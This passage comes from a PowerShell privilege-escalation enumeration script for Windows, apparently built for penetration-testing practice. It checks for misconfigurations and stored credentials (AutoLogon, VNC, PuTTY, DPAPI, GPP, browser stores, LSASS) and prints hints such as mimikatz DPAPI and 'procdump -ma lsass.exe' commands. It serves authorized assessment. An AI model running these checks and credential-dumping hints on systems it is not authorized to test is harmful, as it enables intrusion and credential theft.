        Add-Result 'B4' 'Local Administrators' 'NOT_VULN' 'admin group not enumerable' ''
    }
}

# B5 - Membership of EVERY other non-empty local group. B3 only checks the
# CURRENT token's groups (whoami /groups), which misses the common OSCP case:
# some OTHER account - whose creds you already hold from loot, a config file,
# or an earlier foothold - is a member of a group like Backup Operators or
# Remote Management Users. That membership is only an escalation/lateral path
# once you hold that account's creds (RunasCs.exe / Invoke-Command / evil-winrm),
# so this is reported INVESTIGATE, never VULNERABLE, per the file's design rule.
# Administrators is skipped here since B4 already covers it in full.
function Test-AllLocalGroups {
    Write-Section "B5. Other Local Group Membership"

    # Notes + vault refs for groups with a known abuse primitive once you hold
    # creds for a member account. Anything not in this map still gets listed
    # (per request: show every non-empty group) but without the extra context.
    $interesting = @{
        'Backup Operators'                = @{ Note = 'SeBackupPrivilege/SeRestorePrivilege - SAM/NTDS dump, DLL hijack via restore'; Vault = 'Group Membership - Backup Operators.md' }
        'Server Operators'                = @{ Note = 'can reconfigure services on a DC'; Vault = 'Group Membership - Server Operators.md' }
        'Account Operators'               = @{ Note = 'can modify non-admin accounts/groups'; Vault = 'Group Membership - Account Operators.md' }
        'Print Operators'                 = @{ Note = 'SeLoadDriverPrivilege via print driver install'; Vault = '' }
        'Remote Management Users'         = @{ Note = 'WinRM access (Enter-PSSession / evil-winrm) as this account'; Vault = '' }
        'Remote Desktop Users'            = @{ Note = 'RDP access as this account'; Vault = '' }
        'Hyper-V Administrators'          = @{ Note = 'full control of VMs - can access VM disks'; Vault = '' }
        'Distributed COM Users'           = @{ Note = 'DCOM activation - lateral movement'; Vault = '' }
        'Network Configuration Operators' = @{ Note = 'can modify network config / some driver installs'; Vault = '' }
        'Power Users'                     = @{ Note = 'legacy elevated rights on some builds'; Vault = '' }
    }

    $groupNames = @()
    try {
        $groupNames = (Get-LocalGroup -ErrorAction Stop).Name
    } catch {
        $raw = net.exe localgroup 2>$null
        if ($raw) {
            $groupNames = $raw | Where-Object { $_ -match '^\*' } | ForEach-Object { $_.TrimStart('*') }
        }
    }

    if (-not $groupNames) {
        Write-Ok "Could not enumerate local groups"
        Add-Result 'B5' 'Other Local Group Membership' 'NOT_VULN' 'local groups not enumerable' ''
        return
    }

    $anyShown = $false
    foreach ($gName in $groupNames) {
        if ($gName -eq 'Administrators') { continue }

        $members = @()
        try {
            $members = Get-LocalGroupMember -Group $gName -ErrorAction Stop | ForEach-Object { $_.Name }
        } catch {
            $raw = net.exe localgroup "$gName" 2>$null
            if ($raw) {
                $members = $raw | Select-Object -Skip 6 | Where-Object { $_ -and $_ -notmatch 'completed successfully' }
            }
        }
        if (-not $members) { continue }

        $anyShown = $true
        $info = $interesting[$gName]
        $grpCmd = "Get-LocalGroupMember -Group '$gName'   (fallback: net.exe localgroup `"$gName`")"
        if ($info) {
            Write-Invest "Group '$gName' has members - $($info.Note):" -Cmd $grpCmd
            Add-Result 'B5' 'Other Local Group Membership' 'INVESTIGATE' "$gName members: $($members -join ', ') - $($info.Note)" $info.Vault
        } else {
            Write-Info "Group '$gName' has members:"
        }
        foreach ($m in $members) { Write-Info "  $m" }
    }

    if (-not $anyShown) {
        Write-Ok "No other non-empty local groups found"
        Add-Result 'B5' 'Other Local Group Membership' 'NOT_VULN' 'no non-empty groups besides Administrators' ''
    }
}

# ==============================================================================
# GROUP C  -  SCHEDULED TASKS
# ==============================================================================

# Is this task's run-as principal MORE privileged than the current token?
# A task you can write that already runs AS YOU is not privilege escalation - it
# is just your own task. We only escalate by hijacking a task that runs as SYSTEM
# or another privileged principal. This gate is what stops the per-user task flood
# (OneDrive/Zoom/Google user tasks named with your own SID).
function Test-TaskRunsPrivileged {
    param($Task)
    $uid = $Task.Principal.UserId
    if (-not $uid) {
        # No explicit user - GroupId (e.g. BUILTIN\Users) or logon-type based. Treat
        # SYSTEM/Administrators group principals as privileged, otherwise not.
        $gid = $Task.Principal.GroupId
        if ($gid -match 'SYSTEM|S-1-5-18|Administrators|S-1-5-32-544') { return $true }
        return $false
    }
    # Privileged principals worth hijacking.
    if ($uid -match 'S-1-5-18|S-1-5-19|S-1-5-20' -or
        $uid -match '^(NT AUTHORITY\\)?(SYSTEM|LOCAL SERVICE|NETWORK SERVICE)$' -or
        $uid -match 'Administrator') { return $true }
    # Runs as the current user (SID or short name) - not escalation.
    $mySid = (Get-TokenSids)[0]
    if ($uid -eq $mySid) { return $false }
    if ($uid -match [regex]::Escape($script:CurrentUser)) { return $false }
    # Runs as some OTHER (non-current, non-service) user - potentially lateral,
    # report as INVESTIGATE rather than VULNERABLE via the caller.
    return $true
}

function Test-ScheduledTaskPerms {
    Write-Section "C. Scheduled Tasks"

    $xmlVault = 'Scheduled Tasks - Task XML Permissions.md'
    $binVault = 'Scheduled Tasks - Writable Binary.md'
    $systemCount = 0
    $flagged = $false

    foreach ($task in (Get-ScheduledTasksCached)) {
        $uid = $task.Principal.UserId
        $isSystem = ($uid -eq 'S-1-5-18' -or $uid -match 'SYSTEM')

        # Only a task running as a HIGHER-privileged principal is a hijack target.
        # Skip tasks that run as the current user (their writable files are not EoP).
        if (-not (Test-TaskRunsPrivileged $task)) {
            if ($isSystem) { $systemCount++ }
            continue
        }

        $runAs = if ($uid) { $uid } elseif ($task.Principal.GroupId) { $task.Principal.GroupId } else { 'unknown' }

        # Writable task XML on disk (running as a privileged principal)
        $taskFile = Join-Path "$env:WINDIR\System32\Tasks$($task.TaskPath)" $task.TaskName
        if (Test-Path $taskFile) {
            if (Test-Writable $taskFile) {
                Write-Found "Writable task XML (runs as $runAs): $($task.TaskPath)$($task.TaskName)" -Cmd "[System.IO.File]::OpenWrite('$taskFile')"
                Add-Result 'C1' 'Task XML Writable' 'VULNERABLE' "$($task.TaskName) XML writable, runs as $runAs" $xmlVault
                $flagged = $true
            }
        }

        # Writable task binary (running as a privileged principal)
        $exec = $task.Actions.Execute
        if ($exec) {
            $exec = [System.Environment]::ExpandEnvironmentVariables(($exec -replace '"',''))
            if ($exec -and (Test-Path $exec) -and ($exec -notmatch '^[A-Za-z]:\\Windows\\')) {
                if ((Test-AclWritable $exec) -or (Test-Writable $exec)) {
                    Write-Found "Writable task binary (runs as $runAs): $($task.TaskName) -> $exec" -Cmd "Get-Acl '$exec'   (fallback: [System.IO.File]::OpenWrite('$exec'))"
                    Add-Result 'C2' 'Task Binary Writable' 'VULNERABLE' "$($task.TaskName) -> $exec (runs as $runAs)" $binVault
                    $flagged = $true
                }
            }
        }

        if ($isSystem) { $systemCount++ }
    }

    if ($systemCount -gt 0) {
        Write-Invest "$systemCount task(s) run as SYSTEM - review triggers you can influence" -Cmd "Get-ScheduledTask | Where-Object { `$_.Principal.UserId -eq 'S-1-5-18' -or `$_.Principal.UserId -match 'SYSTEM' }"
        Add-Result 'C3' 'SYSTEM Scheduled Tasks' 'INVESTIGATE' "$systemCount tasks run as SYSTEM" $binVault
    }
    if (-not $flagged) {
        Write-Ok "No writable privileged-task files or binaries found"
        Add-Result 'C1' 'Scheduled Task Perms' 'NOT_VULN' 'no writable privileged task files/binaries' ''
    }
}

# ==============================================================================
# GROUP D  -  REGISTRY
# ==============================================================================

# D1 - AlwaysInstallElevated (both HKLM and HKCU must be 1).
function Test-AlwaysInstallElevated {
    Write-Section "D1. AlwaysInstallElevated"

    $hklm = Get-RegVal 'HKLM\Software\Policies\Microsoft\Windows\Installer' 'AlwaysInstallElevated'
    $hkcu = Get-RegVal 'HKCU\Software\Policies\Microsoft\Windows\Installer' 'AlwaysInstallElevated'

    if ($hklm -eq 1 -and $hkcu -eq 1) {
        Write-Found "AlwaysInstallElevated enabled in BOTH hives (MSI runs as SYSTEM)" -Cmd "Get-ItemProperty 'HKLM:\Software\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated; Get-ItemProperty 'HKCU:\Software\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated"
        Add-Result 'D1' 'AlwaysInstallElevated' 'VULNERABLE' 'HKLM+HKCU both = 1' 'AlwaysInstallElevated.md'
    } else {
        Write-Ok "AlwaysInstallElevated not enabled"
        Add-Result 'D1' 'AlwaysInstallElevated' 'NOT_VULN' 'not enabled in both hives' ''
    }
}

# D2 - Writable AutoRun / RunOnce / IFEO / Environment keys.
# Only HKLM-rooted keys are escalation: a writable HKLM Run key runs your payload
# at ANY user's logon (including admins). HKCU keys are writable by definition -
# they are the current user's own hive - so a writable HKCU Run key runs code only
# as yourself and is NOT privilege escalation. HKCU values are still listed for
# review but never reported VULNERABLE.
function Test-AutoRunRegistry {
    Write-Section "D2. AutoRun / Startup Registry Keys"

    $privilegedKeys = @(
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run',
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
        'HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options',
        'HKLM:\System\CurrentControlSet\Control\Session Manager\Environment'
    )
    $reviewKeys = @(
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run',
        'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run',
        'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce',
        'HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce'
    )
    $flagged = $false
    foreach ($k in $privilegedKeys) {
        if (-not (Test-Path $k)) { continue }
        $grant = Test-AclWritable $k -Registry
        if ($grant) {
            Write-Found "Writable HKLM autorun key: $k  (via $grant)" -Cmd "Get-Acl '$k'"
            Add-Result 'D2' 'AutoRun Registry' 'VULNERABLE' "$k writable (via $grant)" 'AutoRun Registry.md'
            $flagged = $true
        }
    }
    # List existing autorun values (HKLM+HKCU) for manual review - not a finding.
    foreach ($k in $reviewKeys) {
        $props = Get-ItemProperty $k -ErrorAction SilentlyContinue
        if ($props) {
            $props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object {
                Write-Invest "AutoRun [$([regex]::Replace($k,'.*\\',''))]: $($_.Name) = $($_.Value)" -Cmd "Get-ItemProperty '$k'"
            }
        }
    }
    if (-not $flagged) {
        Write-Ok "No writable HKLM autorun registry keys"
        Add-Result 'D2' 'AutoRun Registry' 'NOT_VULN' 'HKLM autorun keys not writable' ''
    }
}

# D3 - AutoLogon plaintext credentials in the registry.
function Test-AutoLogon {
    Write-Section "D3. AutoLogon Credentials"

    $key = 'HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon'
    $pass = Get-RegVal $key 'DefaultPassword'
    if ($pass) {
        $user = Get-RegVal $key 'DefaultUserName'
        $dom  = Get-RegVal $key 'DefaultDomainName'
        Write-Found "AutoLogon credentials found: $dom\$user : $pass" -Cmd "Get-ItemProperty 'HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon' -Name DefaultPassword,DefaultUserName,DefaultDomainName"
        Add-Result 'D3' 'AutoLogon Credentials' 'VULNERABLE' "$dom\$user : $pass" 'Credential Hunting - Autologon Registry.md'
    } else {
        Write-Ok "AutoLogon not configured"
        Add-Result 'D3' 'AutoLogon Credentials' 'NOT_VULN' 'no DefaultPassword' ''
    }
}

# D4 - Credentials in known third-party registry locations (VNC/Putty/etc).
function Test-RegistryCredentials {
    Write-Section "D4. Registry Credential Keys"

    $targets = @(
        @{ Key = 'HKCU\Software\ORL\WinVNC3';                       Val = 'Password';  Vault = 'Credential Hunting - Registry Credentials.md' },
        @{ Key = 'HKLM\SOFTWARE\RealVNC\WinVNC4';                   Val = 'Password';  Vault = 'Credential Hunting - Registry Credentials.md' },
        @{ Key = 'HKCU\Software\TightVNC\Server';                   Val = 'Password';  Vault = 'Credential Hunting - TightVNC Registry.md' },
        @{ Key = 'HKCU\Software\SimonTatham\PuTTY\Sessions';        Val = '';          Vault = 'Credential Hunting - Putty Saved Sessions.md' }
    )
    $found = $false
    foreach ($t in $targets) {
        if ($t.Val) {
            $v = Get-RegVal $t.Key $t.Val
            if ($v) {
                Write-Found "Registry credential: $($t.Key)\$($t.Val)" -Cmd "Get-ItemProperty '$($t.Key)' -Name '$($t.Val)'"
                Add-Result 'D4' 'Registry Credentials' 'VULNERABLE' "$($t.Key)\$($t.Val)" $t.Vault
                $found = $true
            }
        } else {
            $psKey = $t.Key -replace '^HKCU\\','HKCU:\' -replace '^HKLM\\','HKLM:\'
            if (Test-Path $psKey) {
                $sessions = Get-ChildItem $psKey -ErrorAction SilentlyContinue
                foreach ($s in $sessions) {
                    $proxyPass = (Get-ItemProperty $s.PSPath -ErrorAction SilentlyContinue).ProxyPassword
                    if ($proxyPass) {
                        Write-Found "PuTTY saved proxy password in session: $(Split-Path $s.PSPath -Leaf)" -Cmd "Get-ChildItem 'HKCU:\Software\SimonTatham\PuTTY\Sessions'; Get-ItemProperty '$($s.PSPath)' -Name ProxyPassword"
                        Add-Result 'D4' 'Registry Credentials' 'VULNERABLE' "PuTTY session $(Split-Path $s.PSPath -Leaf)" $t.Vault
                        $found = $true
                    }
                }
            }
        }
    }
    if (-not $found) {
        Write-Ok "No credentials in known registry locations"
        Add-Result 'D4' 'Registry Credentials' 'NOT_VULN' 'no known registry creds' ''
    }
}

# ==============================================================================
# GROUP E  -  CREDENTIAL HUNTING
# ==============================================================================

# E1 - Credential Manager (cmdkey) + DPAPI blobs.
function Test-StoredCredentials {
    Write-Section "E1. Stored Credentials (cmdkey) + DPAPI Blobs"

    $found = $false
    $cmdkey = cmdkey.exe /list 2>$null | Out-String
    if ($cmdkey -match 'Target:') {
        Write-Found "Stored credentials in Credential Manager:" -Cmd 'cmdkey.exe /list'
        ($cmdkey -split "`n") | Where-Object { $_ -match 'Target:|User:|Type:' } | ForEach-Object { Write-Invest "  $($_.Trim())" }
        Write-Invest "  Use: runas /savecred /user:<username> cmd.exe"
        Add-Result 'E1' 'Stored Credentials / DPAPI' 'VULNERABLE' 'cmdkey stored credentials present' 'Credential Hunting - cmdkey.md'
        $found = $true
    }
    $dpapiDirs = @(
        "$env:APPDATA\Microsoft\Credentials",
        "$env:LOCALAPPDATA\Microsoft\Credentials",
        "$env:APPDATA\Microsoft\Protect"
    )
    foreach ($d in $dpapiDirs) {
        $blobs = Get-ChildItem $d -Force -ErrorAction SilentlyContinue -File
        if ($blobs) {
            Write-Found "DPAPI blob files in $d ($($blobs.Count))" -Cmd "Get-ChildItem '$d' -Force -File"
            Write-Invest "  Decrypt: mimikatz 'sekurlsa::dpapi' then 'dpapi::cred /in:<path>'"
            Add-Result 'E1' 'Stored Credentials / DPAPI' 'INVESTIGATE' "DPAPI blobs in $d" 'Credential Hunting - DPAPI.md'
            $found = $true
        }
    }
    if (-not $found) {
        Write-Ok "No stored credentials or DPAPI blobs"
        Add-Result 'E1' 'Stored Credentials / DPAPI' 'NOT_VULN' 'none found' ''
    }
}

# E2 - GPP cPassword in SYSVOL / local cache.
function Test-GPPPasswords {
    Write-Section "E2. GPP cPassword"

    $paths = @("$env:ALLUSERSPROFILE\Microsoft\Group Policy\History", "$env:WINDIR\SYSVOL")
    $found = $false
    foreach ($p in $paths) {
        $files = Get-ChildItem $p -Recurse -Include 'Groups.xml','Services.xml','ScheduledTasks.xml','DataSources.xml','Printers.xml' -ErrorAction SilentlyContinue
        foreach ($f in $files) {
            if ((Get-Content $f.FullName -ErrorAction SilentlyContinue) -match 'cpassword') {
                Write-Found "GPP cPassword in: $($f.FullName)" -Cmd "Get-ChildItem '$p' -Recurse -Include Groups.xml,Services.xml,ScheduledTasks.xml,DataSources.xml,Printers.xml; Get-Content '$($f.FullName)' | Select-String cpassword"
                Write-Invest "  Decrypt: gpp-decrypt <cpassword> (Kali)"
                Add-Result 'E2' 'GPP cPassword' 'VULNERABLE' "$($f.FullName)" 'Credential Hunting - GPP cPassword.md'
                $found = $true
            }
        }
    }
    if (-not $found) {
        Write-Ok "No GPP cPassword files found"
        Add-Result 'E2' 'GPP cPassword' 'NOT_VULN' 'no GPP files' ''
    }
}

# E3 - Small file-based credential hunts (history, unattend, configs, backups).
function Test-CredentialFiles {
    Write-Section "E3. File-Based Credential Hunting"

    $hits = 0

    $psHist = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt"
    if (Test-Path $psHist) {
        Write-Found "PowerShell history: $psHist" -Cmd "Test-Path '$psHist'"
        Add-Result 'E3' 'PowerShell History' 'INVESTIGATE' 'ConsoleHost_history.txt present' 'Credential Hunting - PowerShell History.md'
        $hits++
    }

    $unattend = Get-ChildItem "$env:WINDIR\Panther","$env:WINDIR\System32\Sysprep" -Include 'Unattend.xml','Autounattend.xml','sysprep.xml','sysprep.inf' -Recurse -ErrorAction SilentlyContinue
    if ($unattend) {
        foreach ($u in $unattend) {
            Write-Found "Unattend/sysprep file: $($u.FullName)" -Cmd "Get-ChildItem `"`$env:WINDIR\Panther`",`"`$env:WINDIR\System32\Sysprep`" -Include Unattend.xml,Autounattend.xml,sysprep.xml,sysprep.inf -Recurse"
            Add-Result 'E3' 'Unattend Files' 'VULNERABLE' "$($u.FullName)" 'Credential Hunting - Unattended Install Files.md'
        }
        $hits++
    }

    foreach ($hive in @('C:\Windows\System32\config\SAM','C:\Windows\System32\config\SYSTEM')) {
        $repair = $hive -replace 'System32\\config','Repair'
        if (Test-Path $repair) {
            Write-Found "Backup hive readable: $repair" -Cmd "Test-Path '$repair'"
            Add-Result 'E3' 'SAM/SYSTEM Backup' 'VULNERABLE' "$repair" 'Credential Hunting - SAM SYSTEM Hashes.md'
            $hits++
        }
    }

    $wsl = Get-ChildItem "$env:LOCALAPPDATA\Packages" -Recurse -Filter '.bash_history' -Force -ErrorAction SilentlyContinue
    if ($wsl) {
        Write-Invest "WSL .bash_history found ($($wsl.Count))" -Cmd "Get-ChildItem `"`$env:LOCALAPPDATA\Packages`" -Recurse -Filter .bash_history -Force"
        Add-Result 'E3' 'WSL Bash History' 'INVESTIGATE' 'WSL bash history present' 'Credential Hunting - WSL Bash History.md'
        $hits++
    }

    $mremote = Get-ChildItem "$env:APPDATA\mRemoteNG" -Filter 'confCons.xml' -Recurse -ErrorAction SilentlyContinue
    if ($mremote) {
        Write-Found "mRemoteNG confCons.xml found" -Cmd "Get-ChildItem `"`$env:APPDATA\mRemoteNG`" -Filter confCons.xml -Recurse"
        Add-Result 'E3' 'mRemoteNG' 'VULNERABLE' 'confCons.xml present' 'Credential Hunting - mRemoteNG.md'
        $hits++
    }

    $sticky = Get-ChildItem "$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState" -Filter 'plum.sqlite' -ErrorAction SilentlyContinue
    if ($sticky) {
        Write-Invest "Sticky Notes plum.sqlite found" -Cmd "Get-ChildItem `"`$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState`" -Filter plum.sqlite"
        Add-Result 'E3' 'Sticky Notes' 'INVESTIGATE' 'plum.sqlite present' 'Credential Hunting - Sticky Notes.md'
        $hits++
    }

    if ($hits -eq 0) {
        Write-Ok "No obvious credential files found"
        Add-Result 'E3' 'File Credential Hunting' 'NOT_VULN' 'none found' ''
    }
}

# E4 - Browser credential stores.
function Test-BrowserCreds {
    Write-Section "E4. Browser Credential Stores"

    $targets = @(
        "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data",
        "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data",
        "$env:APPDATA\Mozilla\Firefox\Profiles"
    )
    $found = $false
    foreach ($t in $targets) {
        if (Test-Path $t) {
            Write-Invest "Browser cred store: $t" -Cmd "Test-Path '$t'"
            Add-Result 'E4' 'Browser Credentials' 'INVESTIGATE' "$t" 'Browser Credential Harvesting.md'
            $found = $true
        }
    }
    if (-not $found) {
        Write-Ok "No browser credential stores found"
        Add-Result 'E4' 'Browser Credentials' 'NOT_VULN' 'none found' ''
    }
}

# E5 - LSASS protection posture + WDigest (does not dump, only assesses).
function Test-LsassPosture {
    Write-Section "E5. LSASS Protection & WDigest"

    $ppl = Get-RegVal 'HKLM\SYSTEM\CurrentControlSet\Control\Lsa' 'RunAsPPL'
    $wdigest = Get-RegVal 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential'

    $pplDisplay = if ([string]::IsNullOrEmpty($ppl)) { 'not set' } else { $ppl }
    Write-Info "RunAsPPL: $pplDisplay"
    if ($wdigest -eq 1) {
        Write-Found "WDigest UseLogonCredential=1 -> plaintext creds recoverable from LSASS" -Cmd "Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' -Name UseLogonCredential"
        Add-Result 'E5' 'WDigest Authentication' 'VULNERABLE' 'UseLogonCredential=1' 'Credential Hunting - WDigest.md'
    } else {
        Write-Invest "LSASS dump possible with admin (Task Manager / procdump -ma lsass.exe)" -Cmd "Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' -Name RunAsPPL"
        Add-Result 'E5' 'LSASS Protection' 'INVESTIGATE' "RunAsPPL=$pplDisplay, WDigest not forced" 'Credential Hunting - LSASS Dump.md'
    }
}

# ==============================================================================
# GROUP F  -  FILESYSTEM
# ==============================================================================

# F1 - Writable directories on %PATH% (DLL hijack / binary planting).
function Test-PathHijack {
    Write-Section "F1. Writable PATH Directories (DLL/Binary Hijack)"

    $sysPath = (Get-RegVal 'HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment' 'Path')
    Write-Info "System PATH: $sysPath"
    $dirs = ($env:Path -split ';') | Where-Object { $_ } | Select-Object -Unique
    $flagged = $false
    foreach ($d in $dirs) {
        $expanded = [System.Environment]::ExpandEnvironmentVariables($d)
        if (-not (Test-Path $expanded)) { continue }
        if (Test-Writable $expanded) {
            $userScoped = ($expanded -match [regex]::Escape($env:USERPROFILE) -or $expanded -match 'WindowsApps')
            $f1Cmd = "[System.IO.File]::Create((Join-Path '$expanded' ([System.IO.Path]::GetRandomFileName()))).Close()   # on `$env:Path entry $expanded"
            if ($userScoped) {
                Write-Invest "Writable user PATH dir (limited impact): $expanded" -Cmd $f1Cmd
                Add-Result 'F1' 'Writable PATH Dir' 'INVESTIGATE' "$expanded (user-scoped)" 'DLL Hijacking.md'
            } else {
                Write-Found "Writable system PATH dir: $expanded" -Cmd $f1Cmd
                Add-Result 'F1' 'Writable PATH Dir' 'VULNERABLE' "$expanded" 'DLL Hijacking.md'
                $flagged = $true
            }
        }
    }
    if (-not $flagged) {
        Write-Ok "No writable system PATH directories"
        Add-Result 'F1' 'Writable PATH Dir' 'NOT_VULN' 'no writable system PATH dirs' ''
    }
}

# F2 - Writable directories inside Program Files / ProgramData (service DLL/EXE hijack).
function Test-WritableProgramDirs {
    Write-Section "F2. Writable Program Directories"

    if ($SkipSlow) { Write-Info "Skipped (-SkipSlow)"; return }

    $roots = @('C:\Program Files','C:\Program Files (x86)','C:\ProgramData')
    $flagged = $false
    foreach ($root in $roots) {
        if (-not (Test-Path $root)) { continue }
        $subs = Get-ChildItem $root -Directory -Recurse -Depth 2 -ErrorAction SilentlyContinue
        foreach ($s in $subs) {
            if ($s.FullName -match 'Microsoft\\Windows Defender') { continue }
            if (Test-Writable $s.FullName) {
                Write-Found "Writable: $($s.FullName)" -Cmd "Get-ChildItem '$root' -Directory -Recurse -Depth 2; [System.IO.File]::Create((Join-Path '$($s.FullName)' ([System.IO.Path]::GetRandomFileName()))).Close()"
                Add-Result 'F2' 'Writable Program Dir' 'VULNERABLE' "$($s.FullName)" 'DLL Hijacking.md'
                $flagged = $true
            }
        }
    }
    # C:\ root writable dirs
    foreach ($d in (Get-ChildItem 'C:\' -Directory -ErrorAction SilentlyContinue)) {
        if ($d.Name -match '^(Windows|Program Files.*|Users|ProgramData)$') { continue }
        if (Test-Writable $d.FullName) {
            Write-Found "Writable C:\ root dir: $($d.FullName)" -Cmd "Get-ChildItem 'C:\' -Directory; [System.IO.File]::Create((Join-Path '$($d.FullName)' ([System.IO.Path]::GetRandomFileName()))).Close()"
            Add-Result 'F2' 'Writable Program Dir' 'VULNERABLE' "$($d.FullName)" 'DLL Hijacking.md'
            $flagged = $true
        }
    }
    if (-not $flagged) {
        Write-Ok "No writable non-system program directories"
        Add-Result 'F2' 'Writable Program Dir' 'NOT_VULN' 'none writable' ''
    }
}

# F3 - Startup folder abuse.
function Test-StartupFolders {
    Write-Section "F3. Startup Folder Abuse"

    $sys  = "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
    $user = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"
    $flagged = $false
    if ((Test-Path $sys) -and (Test-Writable $sys)) {
        Write-Found "Writable ALL-USERS startup folder: $sys" -Cmd "[System.IO.File]::Create((Join-Path '$sys' ([System.IO.Path]::GetRandomFileName()))).Close()"
        Add-Result 'F3' 'Startup Folder Abuse' 'VULNERABLE' "$sys writable" 'Startup Folder Abuse.md'
        $flagged = $true
    }
    if (Test-Path $user) {
        Write-Invest "User startup folder writable (user-level persistence only): $user" -Cmd "Test-Path '$user'"
        Add-Result 'F3' 'Startup Folder Abuse' 'INVESTIGATE' "$user (user scope)" 'Startup Folder Abuse.md'
    }
    if (-not $flagged) {
        Write-Ok "All-users startup folder not writable"
        Add-Result 'F3' 'Startup Folder Abuse' 'NOT_VULN' 'system startup not writable' ''
    }
}

# F4 - Read access to sensitive/critical files (no vault note; gap flagged in plan).
function Test-SensitiveFiles {
    Write-Section "F4. Sensitive File Read Access"

    $files = @('C:\Windows\System32\config\SAM','C:\Windows\System32\config\SYSTEM')
    $found = $false
    foreach ($f in $files) {
        if (-not (Test-Path $f)) { continue }
        $grant = Test-AclReadable $f
        if ($grant) {
            Write-Found "Sensitive file readable by token: $f (via $grant)" -Cmd "Get-Acl '$f'"
            Add-Result 'F4' 'Sensitive File Access' 'VULNERABLE' "$f readable (via $grant)" 'Sensitive File Read Access.md'
            $found = $true
        }
    }
    if (-not $found) {
        Write-Ok "SAM/SYSTEM not readable by current token"
        Add-Result 'F4' 'Sensitive File Access' 'NOT_VULN' 'protected' ''
    }
}

# ==============================================================================
# GROUP G  -  CVE QUICK CHECKS
# ==============================================================================

# G1 - HiveNightmare / SeriousSAM (CVE-2021-36934): BUILTIN\Users can read SAM.
function Test-HiveNightmare {
    Write-Section "G1. HiveNightmare / SeriousSAM (CVE-2021-36934)"

    $vault = 'Kernel Exploit - HiveNightmare CVE-2021-36934.md'
    if ($script:BuildNum -lt 17763 -or $script:BuildNum -gt 22000) {
        Write-Ok "Build $($script:BuildNum) outside affected range"
        Add-Result 'G1' 'HiveNightmare' 'NOT_VULN' "build $($script:BuildNum) not affected" ''
        return
    }
    $sam = 'C:\Windows\System32\config\SAM'
    $out = icacls.exe $sam 2>$null | Out-String
    if ($out -match 'BUILTIN\\Users:\(I\)\(RX\)|BUILTIN\\Users:\(RX\)') {
        Write-Found "SAM readable by BUILTIN\Users -> HiveNightmare exploitable" -Cmd "icacls.exe 'C:\Windows\System32\config\SAM'"
        Add-Result 'G1' 'HiveNightmare' 'VULNERABLE' 'SAM ACL exposes read to Users' $vault
    } else {
        Write-Ok "SAM hive ACL does not expose read to BUILTIN\Users"
        Add-Result 'G1' 'HiveNightmare' 'NOT_VULN' 'SAM ACL not exposed' ''
    }
}

# G2 - PrintNightmare: Spooler running + Point-and-Print posture.
function Test-PrintNightmare {
    Write-Section "G2. PrintNightmare (CVE-2021-34527)"

    $vault = 'Kernel Exploit - PrintNightmare CVE-2021-34527.md'
    $spooler = Get-Service -Name Spooler -ErrorAction SilentlyContinue
    if (-not $spooler -or $spooler.Status -ne 'Running') {
        Write-Ok "Print Spooler not running"
        Add-Result 'G2' 'PrintNightmare' 'NOT_VULN' 'spooler not running' ''
        return
    }
    Write-Invest "Print Spooler is RUNNING (build $($script:BuildNum))" -Cmd 'Get-Service -Name Spooler'
    $noWarn = Get-RegVal 'HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint' 'NoWarningNoElevationOnInstall'
    $restrict = Get-RegVal 'HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint' 'RestrictDriverInstallationToAdministrators'
    $g2Cmd = "Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint' -Name NoWarningNoElevationOnInstall,RestrictDriverInstallationToAdministrators"
    if ($noWarn -eq 1 -or $restrict -eq 0) {
        Write-Found "Point-and-Print misconfigured (NoWarning=$noWarn Restrict=$restrict) -> reliable exploit" -Cmd $g2Cmd
        Add-Result 'G2' 'PrintNightmare' 'VULNERABLE' "PointAndPrint NoWarning=$noWarn Restrict=$restrict" $vault
    } else {
        Write-Invest "Spooler running - verify PointAndPrint policy manually" -Cmd $g2Cmd
        Add-Result 'G2' 'PrintNightmare' 'INVESTIGATE' 'spooler running, policy unconfirmed' $vault
    }
}

# G3 - MS17-010 EternalBlue (build heuristic).
function Test-MS17010 {
    Write-Section "G3. MS17-010 (EternalBlue)"

    if ($script:BuildNum -ge 14393) {
        Write-Ok "Build $($script:BuildNum) - MS17-010 not applicable"
        Add-Result 'G3' 'MS17-010' 'NOT_VULN' "build $($script:BuildNum) too new" ''
    } else {
        Write-Invest "Build $($script:BuildNum) may be MS17-010 vulnerable - verify with scanner" -Cmd '[System.Environment]::OSVersion.Version.Build'
        Add-Result 'G3' 'MS17-010' 'INVESTIGATE' "build $($script:BuildNum) - verify" 'Kernel Exploit - MS17-010 EternalBlue.md'
    }
}

# G4 - MS16-032 Secondary Logon (build heuristic).
function Test-MS16032 {
    Write-Section "G4. MS16-032 (Secondary Logon)"

    if ($script:BuildNum -ge 14393) {
        Write-Ok "Build $($script:BuildNum) - MS16-032 patched"
        Add-Result 'G4' 'MS16-032' 'NOT_VULN' "build $($script:BuildNum) patched" ''
    } else {
